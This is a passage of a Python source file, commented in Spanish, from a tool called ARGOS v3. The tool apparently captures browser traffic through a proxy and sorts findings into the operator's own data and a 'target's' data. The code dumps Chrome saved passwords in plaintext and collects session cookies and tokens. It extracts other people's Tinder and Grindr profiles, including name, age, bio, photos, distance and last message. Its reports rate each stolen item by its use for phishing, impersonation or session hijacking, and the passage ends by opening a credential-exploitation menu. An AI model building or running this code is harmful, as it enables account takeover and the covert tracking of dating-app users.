            # Antes: los PATTERNS corrían SOLO sobre tráfico y estos artefactos
            # (js_globals, dom_snapshot, storage, source_files) se guardaban
            # crudos y quedaban sin analizar — datos capturados a la basura.
            # Ahora pasan por el mismo motor. scan() dedupea contra lo ya
            # encontrado en tráfico (PII por valor, credenciales por valor+URL).
            # Cap de tamaño 5MB por artefacto: es una cota anti-DOS del escáner,
            # los artefactos reales van de KBs a ~1MB (dom_snapshot el mayor).
            _n_findings_antes = len(findings)
            _dt_dir = _session_dir / "devtools"
            _arts = [_dt_dir / _n for _n in (
                "js_globals.json", "dom_snapshot.json", "web_storage.json",
                "indexed_db.json", "cache_storage.json", "eval_captures.json",
            )]
            _sf_dir = _dt_dir / "source_files"
            if _sf_dir.exists():
                _arts.extend(sorted(_sf_dir.glob("*.js")))
            for _art in _arts:
                if not _art.is_file() or _art.stat().st_size > 5_000_000:
                    continue
                try:
                    _txt = _art.read_text(encoding="utf-8", errors="ignore")
                    scan(_txt, f"DEVTOOLS {_art.name}", target_url or "", is_response=True,
                         content_type="application/json" if _art.suffix == ".json" else "text/javascript")
                except Exception as _e:
                    print(f"  {Y}[DT] Error escaneando {_art.name}: {_e}{X}")
            _n_dt = len(findings) - _n_findings_antes
            if _n_dt:
                print(f"  {G}{B}[DT] {_n_dt} hallazgo(s) nuevo(s) en artefactos DevTools (motor de detectores){X}")
                if _session_dir is not None:
                    try:
                        save_all(findings, security_findings, storage_findings, dating_profiles, pw_findings,
                                 target_label=domain_filter, session_dir=_session_dir)
                        print(f"  {G}[DT] Reportes regenerados con los hallazgos de DevTools{X}")
                    except Exception as _e:
                        print(f"  {R}[!] Error re-guardando tras DevTools: {_e}{X}")
        except Exception as _dt_err:
            print(f"  {Y}[DT] Error en DevTools Expert: {_dt_err}{X}")

    try:
        ws.close()
    except Exception:
        pass

    # ── Cleanup proxy ──
    if _proxy_proc:
        try:
            _proxy_proc.terminate()
            _proxy_proc.wait(timeout=3)
        except Exception:
            try:
                _proxy_proc.kill()
            except Exception:
                pass
    # SIEMPRE restaurar el proxy del sistema (incluso si mitmdump crasheó)
    try:
        _restore_system_proxy()
    except Exception:
        pass
    if _proxy_queue and _proxy_queue.exists():
        try:
            _proxy_queue.unlink()
        except Exception:
            pass

    # ── Kill Chrome si ARGOS lo lanzó ──
    if chrome_pid:
        try:
            # Verificar que el proceso sigue vivo
            _still_alive = False
            try:
                import psutil
                _still_alive = psutil.pid_exists(chrome_pid)
            except ImportError:
                # Sin psutil, intentar tasklist
                _chk = subprocess.run(['tasklist', '/FI', f'PID eq {chrome_pid}', '/NH'],
                                      capture_output=True, text=True, timeout=3)
                _still_alive = str(chrome_pid) in _chk.stdout
            if _still_alive:
                if sys.platform == "win32":
                    subprocess.run(["taskkill", "/F", "/T", "/PID", str(chrome_pid)],
                                   capture_output=True, timeout=5)
                else:
                    os.kill(chrome_pid, 9)
                print(f"  Chrome (PID {chrome_pid}) terminado.")
            else:
                print(f"  Chrome (PID {chrome_pid}) ya no estaba activo.")
        except Exception:
            pass

    # ── Resumen ──
    print(f"\n{B}{'='*60}{X}")
    print(f"  {B}ARGOS v3 — RESUMEN{X}")
    print(f"{'='*60}")

    own = sum(1 for f in findings if f.get("ownership") == "own")
    exposed = sum(1 for f in findings if f.get("ownership") == "exposed")
    print(f"  Hallazgos propios (TU sesión):  {own}")
    print(f"  Hallazgos expuestos (OBJETIVO): {exposed}")
    print(f"  Headers de seguridad:            {len(security_findings)}")
    print(f"  Items de storage:                 {len(storage_findings)}")
    print(f"  Carpeta: {OUTPUT_DIR}")
    print(f"{B}{'='*60}{X}")

    # ── Menú secundario: explotación de credenciales ──
    if not skip_exploit_menu:
        show_exploit_menu(findings, storage_findings)


def parse_dating_response(url, body, dating_profiles, on_finding=None):
    """Parser estructurado para APIs de Tinder y Grindr.
    Extrae perfiles reales de /v2/recs/core, /v2/matches, /v2/profile
    y los añade a dating_profiles en lugar de mezclarlos con findings de PII."""
    try:
        data = json.loads(body)
    except Exception:
        return

    path = urlparse(url).path.lower()
    host = urlparse(url).netloc.lower()

    # ── Tinder ────────────────────────────────────────────────────────────────
    if "gotinder.com" in host or "tinder.com" in host:

        # Perfil propio
        if "/v2/profile" in path:
            inner = data.get("data", data)
            email = inner.get("account", {}).get("email") or inner.get("email")
            name  = inner.get("name", "")
            uid   = inner.get("_id") or inner.get("id")
            if name or email:
                _upsert_profile(dating_profiles, {
                    "app": "tinder", "role": "own",
                    "id": uid, "name": name, "email": email,
                    "source_url": url,
                }, on_finding=on_finding)

        # Recomendaciones (personas que Tinder muestra — NO son matches)
        elif "/v2/recs/core" in path:
            results = data.get("data", {}).get("results", [])
            for item in results:
                u = item.get("user", {})
                uid  = u.get("_id", "")
                name = u.get("name", "")
                bio  = (u.get("bio") or "")[:300]
                dist = item.get("distance_mi")
                age  = None
                bd   = u.get("birth_date", "")
                if bd and len(bd) >= 4:
                    try: age = datetime.now().year - int(bd[:4])
                    except Exception: pass
                photos = [p.get("url", "") for p in (u.get("photos") or []) if p.get("url")]
                if uid or name:
                    _upsert_profile(dating_profiles, {
                        "app": "tinder", "role": "recommendation",
                        "id": uid, "name": name, "age": age, "bio": bio,
                        "distance_mi": dist, "photos": photos[:3],
                        "source_url": url,
                    }, on_finding=on_finding)

        # Matches (personas con las que hay match — tienen conversación)
        elif "/v2/matches" in path:
            matches = data.get("data", {}).get("matches", [])
            for m in matches:
                other = next((p for p in m.get("persons", []) if p.get("_id") != m.get("_id")), None)
                if not other:
                    # Estructura alternativa
                    other = m
                uid   = other.get("_id", "")
                name  = other.get("name", "")
                bio   = (other.get("bio") or "")[:300]
                photos = [p.get("url", "") for p in (other.get("photos") or []) if p.get("url")]
                msgs  = m.get("messages", [])
                last_msg = msgs[-1].get("message", "") if msgs else ""
                if uid or name:
                    _upsert_profile(dating_profiles, {
                        "app": "tinder", "role": "match",
                        "id": uid, "name": name, "bio": bio,
                        "photos": photos[:3], "messages_count": len(msgs),
                        "last_message": last_msg[:200],
                        "source_url": url,
                    }, on_finding=on_finding)

    # ── Grindr ────────────────────────────────────────────────────────────────
    elif "grindr" in host:
        items = data.get("items") or data.get("profiles") or []
        for item in items:
            p = item.get("data") if isinstance(item.get("data"), dict) else item
            uid  = p.get("profileId", "")
            name = p.get("displayName", "")
            bio  = (p.get("aboutMe") or "")[:300]
            age  = p.get("age")
            dist = p.get("distance")
            if uid or name:
                _upsert_profile(dating_profiles, {
                    "app": "grindr", "role": "nearby",
                    "id": uid, "name": name, "age": age,
                    "bio": bio, "distance_m": dist,
                    "source_url": url,
                }, on_finding=on_finding)


def _upsert_profile(dating_profiles, profile, on_finding=None):
    """Añade o actualiza perfil en la lista (dedup por id)."""
    pid = profile.get("id")
    if pid:
        for existing in dating_profiles:
            if existing.get("id") == pid:
                existing.update({k: v for k, v in profile.items() if v})
                return
    dating_profiles.append(profile)
    # Notificar a la GUI del nuevo perfil
    if on_finding:
        app = profile.get("app", "?").upper()
        role = profile.get("role", "?")
        name = profile.get("name", "?")
        on_finding({
            "type": f"Perfil {app} ({role})",
            "score": 7 if role in ("match", "own") else 5,
            "is_dating_profile": True,
            "value": f"{name} ({profile.get('age', '?')} años)",
            "severity": "medium",
            "ownership": "own" if role == "own" else "exposed",
        })


def _peligro_real(f):
    """Juicio accionable de UN hallazgo: qué peligro real tiene, en 1-2 frases."""
    lab = f.get("type", "").lower()
    own = f.get("ownership") == "own"
    base = f.get("explain", "")
    if any(k in lab for k in ("cookie sesión", "cookie de sesión", "jwt", "oauth", "bearer", "token")):
        p = "Quien tenga este valor usa la sesión SIN contraseña hasta que expire."
        if own:
            p += " Si el export cae en manos de otro (o se sube a un repo/nube), la sesión está comprometida."
    elif "email" in lab:
        p = "Sirve para phishing dirigido con apariencia real (el remitente es válido) y para verificar/escalar identidad en HIBP, LinkedIn, otros servicios."
    elif "dni" in lab:
        p = "Identidad personal: suplantación en trámites, registro de servicios, phishing con datos correctos."
    elif "dirección ip" in lab:
        p = "Geolocalización aproximada y reconocimiento de infraestructura. IP de CDN/servidor no dice nada del usuario."
    elif "tarjeta" in lab or "card" in lab:
        p = "PAN en claro = cobros directos mientras no caduque."
    elif any(k in lab for k in ("api key", "stripe", "sendgrid", "twilio", "aws", "gcp", "google cloud")):
        p = "Acceso a un servicio de pago con su coste: spam (SendGrid/Twilio), cobros (Stripe), consumo cloud (AWS/GCP)."
    elif any(k in lab for k in ("ubicación", "location", "coordenada", "gps")):
        p = "Posición del objetivo en claro: correlacionable con su identidad y su rutina."
    elif "contraseña" in lab or "password" in lab:
        p = "Contraseña en claro: acceso directo a la cuenta y credential-stuffing en otros servicios si la reutiliza."
    else:
        p = "Dato del objetivo en claro: se cruza con otros datos para identificar, contactar o suplantar."
    if own:
        return base + " " + p
    return p if p else base


def generate_verdict(findings, security_findings, storage_findings, session_dir=None, target_label=None):
    """Informe CONCISO: en 6 líneas qué hay, y debajo el peligro real de cada
    hallazgo válido + ruido descartado + acciones mínimas. TXT (formato Jon)."""
    if session_dir is None:
        session_dir = OUTPUT_DIR
    W = lambda fh, s: fh.write(s)

    reales      = [f for f in findings if not f.get("fp_suspect") and f.get("type") != "_error"]
    expuestos   = [f for f in reales if f.get("ownership") == "exposed"]
    propias_raw = [f for f in reales if f.get("ownership") == "own"]
    ruido       = [f for f in findings if f.get("fp_suspect")]
    # Dedup de la propia sesión: la misma cookie repetida en 190 requests
    # es 1 credencial, no 202. Se conserva el nº de apariciones como ×N.
    _own_seen = {}
    for f in propias_raw:
        k = str(f.get("value", f.get("type", "")))
        if k in _own_seen:
            _own_seen[k]["n"] += 1
        else:
            _own_seen[k] = {"f": f, "n": 1}
    _own_pairs  = sorted(_own_seen.values(), key=lambda v: -v["n"])
    propias     = [v["f"] for v in _own_pairs]
    orden = {"critical": 0, "high": 1, "medium": 2, "low": 3, "own_session": 4}
    _sort = lambda lst: sorted(lst, key=lambda f: (orden.get(f.get("severity", "low"), 5), -f.get("score", 0)))
    expuestos, propias = _sort(expuestos), _sort(propias)

    def _w(fh):
        ts = datetime.now().strftime("%Y-%m-%d %H:%M")
        W(fh, "ARGOS — VEREDICTO DE PELIGRO\n")
        W(fh, f"Generado: {ts}   |   Objetivo: {target_label or '?'}\n")
        W(fh, "=" * 70 + "\n\n")

        # ── EN 6 LÍNEAS ──
        W(fh, "EN 6 LÍNEAS\n" + "-" * 70 + "\n")
        peor = expuestos[0] if expuestos else None
        creds_sesion = [f for f in propias if any(k in f.get("type", "").lower() for k in ("cookie", "jwt", "oauth", "token"))]
        W(fh, f"  Hallazgos REALES del objetivo : {len(expuestos)}\n")
        W(fh, f"  Tu sesión en juego            : {len(creds_sesion)} credencial(es) de sesión\n")
        W(fh, f"  Ruido descartado              : {len(ruido)}\n")
        W(fh, f"  Cabeceras HTTP con fallos     : {len(security_findings)} (del objetivo, no tuyo)\n")
        W(fh, f"  Lo peor que hay               : {peor['type']} ({peor['score']}/10) — {_peligro_real(peor)[:90]}{'…' if len(_peligro_real(peor)) > 90 else ''}\n" if peor else "  Lo peor que hay               : nada relevante capturado\n")
        W(fh, f"  Acción mínima                 : {('invalidar la cookie de sesión ' + creds_sesion[0].get('value_display','?')[:20] + ' si no la necesitas') if creds_sesion else ('sin credenciales en juego — no urge nada')}\n")
        W(fh, "\n")

        # ── PELIGRO REAL — expuestos ──
        W(fh, f"PELIGRO REAL — DATOS DEL OBJETIVO ({len(expuestos)})\n" + "-" * 70 + "\n")
        if not expuestos:
            W(fh, "  Nada. La sesión del objetivo no filtró datos de valor.\n")
        for f in expuestos:
            sev = f.get("severity", "?").upper()
            W(fh, f"  [{sev}] {f['type']}  ({f.get('score','?')}/10)\n")
            W(fh, f"     Valor : {f.get('value_display', str(f.get('value',''))[:120])}\n")
            W(fh, f"     De    : {f.get('source','?')} | {f.get('url_display', '')}\n")
            W(fh, f"     PELIGRO: {_peligro_real(f)}\n\n")

        # ── TU SESIÓN EN JUEGO ──
        W(fh, f"TU SESIÓN EN JUEGO ({len(propias)} credential(es) única(s), {len(propias_raw)} apariciones)\n" + "-" * 70 + "\n")
        if not propias:
            W(fh, "  Nada tuyo capturado (o todo filtrado como FP).\n")
        for _pair in _own_pairs:
            f = _pair["f"]
            _n = f"  (×{_pair['n']} apariciones)" if _pair["n"] > 1 else ""
            W(fh, f"  [{f.get('severity','?').upper()}] {f['type']}{_n}\n")
            W(fh, f"     Valor : {f.get('value_display', '')}\n")
            W(fh, f"     PELIGRO: {_peligro_real(f)}\n\n")

        # ── RUIDO ──
        if ruido:
            W(fh, f"RUIDO DESCARTADO ({len(ruido)}) — no es peligro, no hace nada\n" + "-" * 70 + "\n")
            for f in ruido:
                W(fh, f"  [FP] {f['type']}: {f.get('value_display', str(f.get('value',''))[:80])}\n")
                W(fh, f"       {f.get('fp_reason','')}\n")
            W(fh, "\n")

        # ── CABECERAS ──
        if security_findings:
            W(fh, f"CABECERAS HTTP DEL OBJETIVO ({len(security_findings)})\n" + "-" * 70 + "\n")
            for s in security_findings:
                W(fh, f"  [{'!!' if s['type'] == 'missing_header' else ' ~'}] {s['label']} — {s.get('why','')}\n")
            W(fh, "  (Estos fallos son de SU infraestructura: superficie de ataque del objetivo, no riesgo tuyo)\n\n")

        # ── ACCIONES ──
        W(fh, "ACCIONES MÍNIMAS\n" + "-" * 70 + "\n")
        acts = []
        if creds_sesion:
            acts.append("Invalidar/borrar las cookies de sesión listadas si ya no necesitas esa sesión — son la llave completa.")
            acts.append("Tratar esta carpeta de sesión como material sensible: lleva credenciales vivas en texto plano.")
        for f in expuestos:
            lab = f.get("type", "").lower()
            if "email" in lab:
                acts.append(f"Email de objetivo en claro ({f.get('value_display','')[:40]}): útil para phishing dirigido — no reenviar a terceros sin cifrar.")
                break
        if not acts:
            acts.append("Nada urge. Conserva la sesión como registro.")
        for i, a in enumerate(acts, 1):
            W(fh, f"  {i}. {a}\n")
        W(fh, "\n")

    for path in [OUTPUT_DIR / "verdict.txt", session_dir / "verdict.txt"]:
        with open(path, "w", encoding="utf-8") as fh:
            _w(fh)


def generate_inventories(session_dir=None, target_label=None):
    """Vuelca los inventarios estructurados de la sesión a TXT/CSV (formato Jon).
    api_endpoints.csv / graphql_ops.csv / third_parties.csv / header_matrix.txt /
    http_errors.txt. Antes estos datos solo vivían (parcialmente) escondidos
    dentro de los bodies escaneados."""
    if session_dir is None:
        session_dir = OUTPUT_DIR
    for path in [OUTPUT_DIR, session_dir]:
        # ── Endpoints API ──
        with open(path / "api_endpoints.csv", "w", encoding="utf-8", newline="") as fh:
            fh.write("metodo,count,endpoint\n")
            for ep, d in sorted(_API_ENDPOINTS.items(), key=lambda kv: -kv[1]["count"]):
                fh.write(f"{d['method']},{d['count']},{ep}\n")
        # ── GraphQL: mapa replayable ──
        with open(path / "graphql_ops.csv", "w", encoding="utf-8", newline="") as fh:
            fh.write("count,operacion,sha256_hash,variables,url\n")
            for g in sorted(_GRAPHQL_OPS.values(), key=lambda g: -g["count"]):
                fh.write(f"{g['count']},{g['operation']},{g['sha256']},{g['variables']},{g['url']}\n")
        # ── Terceros ──
        with open(path / "third_parties.csv", "w", encoding="utf-8", newline="") as fh:
            fh.write("count,tipo,dominio\n")
            for dom, d in sorted(_THIRD_PARTIES.items(), key=lambda kv: -kv[1]["count"]):
                tipo = "1st_party" if d["first"] else "3rd_party"
                fh.write(f"{d['count']},{tipo},{dom}\n")
        # ── Matriz de cabeceras ──
        with open(path / "header_matrix.txt", "w", encoding="utf-8") as fh:
            fh.write(f"ARGOS — MATRIZ DE CABECERAS  ({target_label or '?'}, {datetime.now().strftime('%Y-%m-%d %H:%M')})\n")
            fh.write("=" * 70 + "\n\n")
            for dom in sorted(_HDR_MATRIX):
                m = _HDR_MATRIX[dom]
                fh.write(f"{dom}\n" + "-" * 60 + "\n")
                if m["req"]:
                    fh.write("  PETICION (lo que el cliente manda):\n")
                    for h, n in sorted(m["req"].items()):
                        fh.write(f"    {h}  (×{n})\n")
                if m["resp"]:
                    fh.write("  RESPUESTA (lo que el servidor acepta/devuelve):\n")
                    for h, n in sorted(m["resp"].items()):
                        fh.write(f"    {h}  (×{n})\n")
                fh.write("\n")
        # ── Vida de cookies de sesión (v3.2) ──
        with open(path / "cookie_lifetimes.txt", "w", encoding="utf-8") as fh:
            _add_cookie_lifetimes(fh)
        # ── Errores HTTP ──
        with open(path / "http_errors.txt", "w", encoding="utf-8") as fh:
            fh.write(f"ARGOS — ERRORES HTTP 4xx/5xx  ({len(_HTTP_ERRORS)} catalogados)\n")
            fh.write("=" * 70 + "\n")
            if not _HTTP_ERRORS:
                fh.write("  Ninguno.\n")
            else:
                from collections import Counter as _Cnt
                por_status = _Cnt(e["status"] for e in _HTTP_ERRORS)
                fh.write("  Resumen: " + ", ".join(f"{s} ×{n}" for s, n in sorted(por_status.items())) + "\n\n")
                for e in _HTTP_ERRORS:
                    fh.write(f"  [{e['status']}] {e['url']}\n")


def save_all(findings, security_findings, storage_findings, dating_profiles=None, pw_findings=None, target_label=None, session_dir=None):
    OUTPUT_DIR.mkdir(parents=True, exist_ok=True)
    ts     = datetime.now().strftime("%Y-%m-%d %H:%M")
    # session_dir externo: re-guardado en la MISMA sesión (tras escanear los
    # artefactos DevTools al final) — no crea una sesión nueva, pisa los
    # reportes de esta para incluir los hallazgos nuevos.
    _final_save = session_dir is None   # el diff solo en la primera guardada
    if session_dir is None:
        ts_dir = datetime.now().strftime("%Y-%m-%d_%H-%M")
        session_dir = OUTPUT_DIR / "sessions" / ts_dir
    session_dir.mkdir(parents=True, exist_ok=True)

    dp = dating_profiles or []
    pw = pw_findings    or []
    data = {
        "generated_at": ts,
        "traffic_findings": findings,
        "security_headers": security_findings,
        "browser_storage": storage_findings,
        "dating_profiles": dp,
        "chrome_passwords": pw,
        "summary": {
            "own_credentials": sum(1 for f in findings if f.get("ownership") == "own" and not f.get("fp_suspect")),
            "exposed_data": sum(1 for f in findings if f.get("ownership") == "exposed" and not f.get("fp_suspect")),
            "false_positives": sum(1 for f in findings if f.get("fp_suspect")),
            "dating_profiles": len(dp),
            "chrome_passwords": len(pw),
            "missing_headers": sum(1 for s in security_findings if s["type"] == "missing_header"),
            "weak_headers": sum(1 for s in security_findings if s["type"] == "weak_header"),
            "storage_items": len(storage_findings),
            "storage_dangerous": sum(1 for s in storage_findings if s.get("severity") == "exposed"),
        }
    }

    def _safe_default(obj):
        if isinstance(obj, bytes):
            return obj.decode("utf-8", errors="replace")
        return str(obj)

    for path in [OUTPUT_DIR / "findings.json", session_dir / "findings.json"]:
        with open(path, "w", encoding="utf-8") as f:
            json.dump(data, f, ensure_ascii=False, indent=2, default=_safe_default)

    def _write_report(f):
        W = f.write

        own          = [x for x in findings if x.get("ownership") == "own"     and not x.get("fp_suspect")]
        exposed_real = [x for x in findings if x.get("ownership") == "exposed" and not x.get("fp_suspect")]
        exposed_fp   = [x for x in findings if x.get("fp_suspect")]
        # Cookies de tráfico se analizan con triage completo en STORAGE — no contarlas como hallazgos独立的
        _trf_cookie_id = "Cookie de sesión"
        own_no_cookies      = [x for x in own          if x.get("type") != _trf_cookie_id]
        exposed_no_cookies  = [x for x in exposed_real if x.get("type") != _trf_cookie_id]
        own_cookie_count    = sum(1 for x in own          if x.get("type") == _trf_cookie_id)
        exposed_cookie_count = sum(1 for x in exposed_real if x.get("type") == _trf_cookie_id)
        critical_own = [x for x in own_no_cookies  if x.get("severity") == "critical"]
        critical_exp = [x for x in exposed_no_cookies if x.get("severity") == "critical"]

        W(f"ARGOS v3 — INFORME DE SESIÓN\n")
        W(f"Generado: {ts}\n")
        W("=" * 70 + "\n\n")

        # ── RESUMEN EJECUTIVO ──────────────────────────────────────────────────
        W("RESUMEN EJECUTIVO\n" + "-" * 70 + "\n")
        W(f"  Hallazgos de tráfico (propios)   : {len(own_no_cookies)}\n")
        if own_cookie_count:
            W(f"    ( + {own_cookie_count} cookies de sesión — ver STORAGE para triage)\n")
        W(f"  Hallazgos de tráfico (expuestos) : {len(exposed_no_cookies)}\n")
        if exposed_cookie_count:
            W(f"    ( + {exposed_cookie_count} cookies de sesión — ver STORAGE para triage)\n")
        W(f"  Críticos totales                 : {len(critical_own) + len(critical_exp)}\n")
        W(f"  Falsos positivos descartados     : {len(exposed_fp)}\n")
        W(f"  Contraseñas Chrome extraídas     : {len(pw)}\n")
        W(f"  Perfiles de citas capturados     : {len(dp)}\n")
        W(f"  Headers de seguridad ausentes    : {sum(1 for s in security_findings if s['type'] == 'missing_header')}\n")
        W(f"  Items de storage del navegador   : {len(storage_findings)}\n")

        if critical_own or critical_exp:
            W(f"\n  !! ALERTAS CRÍTICAS:\n")
            for item in sorted(critical_own + critical_exp, key=lambda x: -x["score"])[:5]:
                W(f"     [{item.get('ownership','?').upper()}] {item['type']}: {item['value'][:100]}\n")
        W("\n")

        # ── HALLAZGOS DE TRÁFICO — PROPIOS ────────────────────────────────────
        # Separar cookies de tráfico (cubiertas con más detalle en STORAGE)
        own_cookies = [x for x in own if x.get("type") == "Cookie de sesión"]
        own_other   = [x for x in own if x.get("type") != "Cookie de sesión"]

        W("TRÁFICO — PROPIOS (tu sesión)\n" + "-" * 70 + "\n")
        if own_other:
            for item in sorted(own_other, key=lambda x: -x["score"]):
                sev = item.get("severity", "?").upper()
                src = item.get("source", "")
                ts_ = item.get("timestamp", "")
                W(f"\n  [{item['score']}/10] [{sev}] {item['type']}")
                if ts_: W(f"  ({ts_})")
                W("\n")
                if src: W(f"  Fuente : {src}\n")
                W(f"  URL    : {item['url']}\n")
                W(f"  Valor  : {item['value']}\n")
                if item.get("explain"): W(f"  Info   : {item['explain']}\n")
        else:
            W("  (ninguno)\n")
        if own_cookies:
            W(f"\n  Nota: {len(own_cookies)} cookies de sesión detectadas en tráfico HTTP.\n")
            W(f"  → Ver análisis completo con flags HttpOnly/Secure y criticidad en sección STORAGE.\n")
        W("\n")

        # ── HALLAZGOS DE TRÁFICO — EXPUESTOS ──────────────────────────────────
        # Separar cookies de tráfico (cubiertas con más detalle en STORAGE)
        exp_cookies = [x for x in exposed_real if x.get("type") == "Cookie de sesión"]
        exp_other   = [x for x in exposed_real if x.get("type") != "Cookie de sesión"]

        W("TRÁFICO — EXPUESTOS (datos del objetivo)\n" + "-" * 70 + "\n")
        if exp_other:
            for item in sorted(exp_other, key=lambda x: -x["score"]):
                sev = item.get("severity", "?").upper()
                src = item.get("source", "")
                ts_ = item.get("timestamp", "")
                W(f"\n  [{item['score']}/10] [{sev}] {item['type']}")
                if ts_: W(f"  ({ts_})")
                W("\n")
                if src: W(f"  Fuente : {src}\n")
                W(f"  URL    : {item['url']}\n")
                W(f"  Valor  : {item['value']}\n")
                if item.get("explain"): W(f"  Info   : {item['explain']}\n")
        else:
            W("  (ninguno)\n")
        if exp_cookies:
            W(f"\n  Nota: {len(exp_cookies)} cookies de sesión detectadas en tráfico HTTP.\n")
            W(f"  → Ver análisis completo con flags HttpOnly/Secure y criticidad en sección STORAGE.\n")
        W("\n")

        # ── FALSOS POSITIVOS ───────────────────────────────────────────────────
        if exposed_fp:
            W(f"TRÁFICO — DESCARTADOS COMO FALSO POSITIVO ({len(exposed_fp)} total)\n" + "-" * 70 + "\n")
            for item in sorted(exposed_fp, key=lambda x: -x["score"]):
                W(f"  [FP] {item['type']}: {item['value'][:120]}\n")
                W(f"       Razón: {item.get('fp_reason','')}\n")
            W("\n")

        # ── CONTRASEÑAS CHROME ─────────────────────────────────────────────────
        if pw:
            W(f"CONTRASEÑAS GUARDADAS EN CHROME — {len(pw)} entradas\n" + "-" * 70 + "\n")
            W("  RIESGO: accesibles sin admin, solo con acceso a la sesión Windows.\n\n")
            for i, p in enumerate(pw, 1):
                W(f"  [{i:03d}] Perfil: {p.get('profile','Default')}\n")
                W(f"        URL    : {p.get('url','')}\n")
                W(f"        Usuario: {p.get('username','')}\n")
                W(f"        Clave  : {p.get('password','')}\n")
                W(f"        Usos   : {p.get('times_used',0)}\n")
                if p.get('date_last_used'): W(f"        Último : {p.get('date_last_used')}\n")
                W("\n")

        # ── APPS DE CITAS ──────────────────────────────────────────────────────
        if dp:
            own_prof = [p for p in dp if p.get("role") == "own"]
            matches  = [p for p in dp if p.get("role") == "match"]
            recs     = [p for p in dp if p.get("role") == "recommendation"]
            nearby   = [p for p in dp if p.get("role") == "nearby"]

            W(f"APPS DE CITAS — {len(dp)} perfiles capturados\n" + "-" * 70 + "\n")
            if own_prof:
                W(f"\n  TU PERFIL ({len(own_prof)})\n")
                for p in own_prof:
                    W(f"    App: {p.get('app','?').upper()} | Nombre: {p.get('name','?')} | Email: {p.get('email','')}\n")
                    if p.get('id'):    W(f"    ID: {p['id']}\n")
                    if p.get('bio'):   W(f"    Bio: {p['bio']}\n")
            if matches:
                W(f"\n  MATCHES — {len(matches)} personas con match\n")
                for p in matches:
                    W(f"    [{p.get('app','?').upper()}] {p.get('name','?')} (ID: {p.get('id','?')})\n")
                    if p.get('bio'):              W(f"      Bio: {p['bio']}\n")
                    if p.get('age'):              W(f"      Edad: {p['age']}\n")
                    if p.get('messages_count'):   W(f"      Mensajes: {p['messages_count']}\n")
                    if p.get('last_message'):     W(f"      Último msg: {p['last_message']}\n")
            if recs:
                W(f"\n  RECOMENDACIONES TINDER — {len(recs)} perfiles mostrados\n")
                for p in recs:
                    W(f"    {p.get('name','?')} | {p.get('age','?')} años | {p.get('distance_mi','?')} mi\n")
                    if p.get('bio'):   W(f"      Bio: {p['bio']}\n")
                    if p.get('id'):    W(f"      ID: {p['id']}\n")
            if nearby:
                W(f"\n  PERFILES CERCANOS GRINDR — {len(nearby)}\n")
                for p in nearby:
                    W(f"    {p.get('name','?')} | {p.get('age','?')} años | {p.get('distance_m','?')}m\n")
                    if p.get('bio'):   W(f"      Bio: {p['bio']}\n")
                    if p.get('id'):    W(f"      ID: {p['id']}\n")
            W("\n")

        # ── SEGURIDAD ──────────────────────────────────────────────────────────
        if security_findings:
            W(f"SEGURIDAD — CABECERAS HTTP ({len(security_findings)} problemas)\n" + "-" * 70 + "\n")
            for s in security_findings:
                icon = "!!" if s["type"] == "missing_header" else " ~"
                W(f"  [{icon}] {s['label']}\n")
                W(f"       URL: {s['url']}\n")
                W(f"       Por qué importa: {s['why']}\n")
            W("\n")

        # ── STORAGE ────────────────────────────────────────────────────────────
        if storage_findings:
            W(f"STORAGE DEL NAVEGADOR ({len(storage_findings)} items analizados)\n" + "-" * 70 + "\n")
            for sf in storage_findings:
                sev = sf.get("severity", "?").upper()
                crit = sf.get("cookie_criticality", "")
                triage = sf.get("cookie_triage", "")
                label = sf['label']
                if crit:
                    label = f"{label} [{crit}]"
                W(f"  [{sev}] {label}\n")
                if sf.get("domain"):      W(f"    Dominio : {sf['domain']}\n")
                if sf.get("key"):         W(f"    Clave   : {sf['key']}\n")
                if sf.get("value_preview"): W(f"    Valor   : {sf['value_preview']}\n")
                if triage:                W(f"    Triage  : {triage}\n")
                elif sf.get("explain"):  W(f"    Info    : {sf['explain']}\n")
                for flag in sf.get("flags", []):
                    W(f"    ! {flag}\n")

    for path in [OUTPUT_DIR / "report.txt", session_dir / "report.txt"]:
        with open(path, "w", encoding="utf-8") as f:
            _write_report(f)

    generate_analysis(findings, security_findings, storage_findings, session_dir)
    generate_attack_surface(findings, security_findings, storage_findings, pw, session_dir)
    generate_attack_checklist(findings, security_findings, storage_findings, pw, session_dir)
    generate_verdict(findings, security_findings, storage_findings, session_dir,
                     target_label=target_label)
    generate_inventories(session_dir, target_label)
    generate_page_env(session_dir)
    generate_api_calls(session_dir)
    generate_auth_map(findings, session_dir, target_label)
    generate_js_urls(findings, session_dir, target_label)
    # diff solo en la primera guardada (sesión nueva) — los re-saves de DevTools
    # pasan session_dir de la MISMA sesión y no deben tocar el diff
    if _final_save:
        generate_session_diff(session_dir)
    generate_html(findings, security_findings, storage_findings, session_dir,
                  dating_profiles=dp, pw_findings=pw, target_label=target_label)

    return session_dir


def generate_analysis(findings, security_findings, storage_findings, session_dir=None):
    from collections import Counter, defaultdict

    lines = []
    w = lines.append
    ts = datetime.now().strftime("%Y-%m-%d %H:%M")

    # Filtrar cookies de tráfico — análisis completo en sección COOKIES (storage_findings)
    _trf_cookie = "Cookie de sesión"
    findings = [f for f in findings if f.get("type") != _trf_cookie]

    w(f"ARGOS — ANALISIS DE VALOR  ({ts})")
    w("=" * 60)
    w("Que encontro, cuanto vale y para que puede usarse.")
    w("")

    # Detectar dominio principal (el mas frecuente en hallazgos reales)
    # Excluir FP findings — sus URLs (JS bundles de terceros) inflan dominios como google.com
    # y desplazan el objetivo real. Los security_findings siempre se incluyen (no tienen fp_suspect).
    all_domains = []
    for f in [x for x in findings if not x.get("fp_suspect")] + security_findings:
        try:
            d = urlparse(f.get("url", "")).netloc
            if d:
                all_domains.append(d)
        except Exception:
            pass
    main_domain = Counter(all_domains).most_common(1)[0][0] if all_domains else ""

    KNOWN_VENDORS = {
        "blackboard.com": "Blackboard Inc. (proveedor LMS, no es el objetivo)",
        "google.com": "Google",
        "microsoft.com": "Microsoft",
        "facebook.com": "Meta/Facebook",
        "nr-data.net": "New Relic (telemetria de rendimiento — tercero)",
        "newrelic.com": "New Relic",
        "ally.ac": "Ally.ac (plugin accesibilidad LMS — tercero)",
        "beamer.io": "Beamer (notificaciones in-app — tercero)",
        "cloudflare.com": "Cloudflare",
    }
    CDN_KEYWORDS = ["cdn", "static", "assets", "nr-data", "bam.", "ally.ac",
                    "beamer", "googletagmanager", "analytics", "doubleclick",
                    "blackboardcdn"]

    def is_third_party(domain):
        if not main_domain:
            return False
        main_root = ".".join(main_domain.split(".")[-2:])
        dom_root  = ".".join(domain.split(".")[-2:])
        if main_root == dom_root:
            return False
        dl = domain.lower()
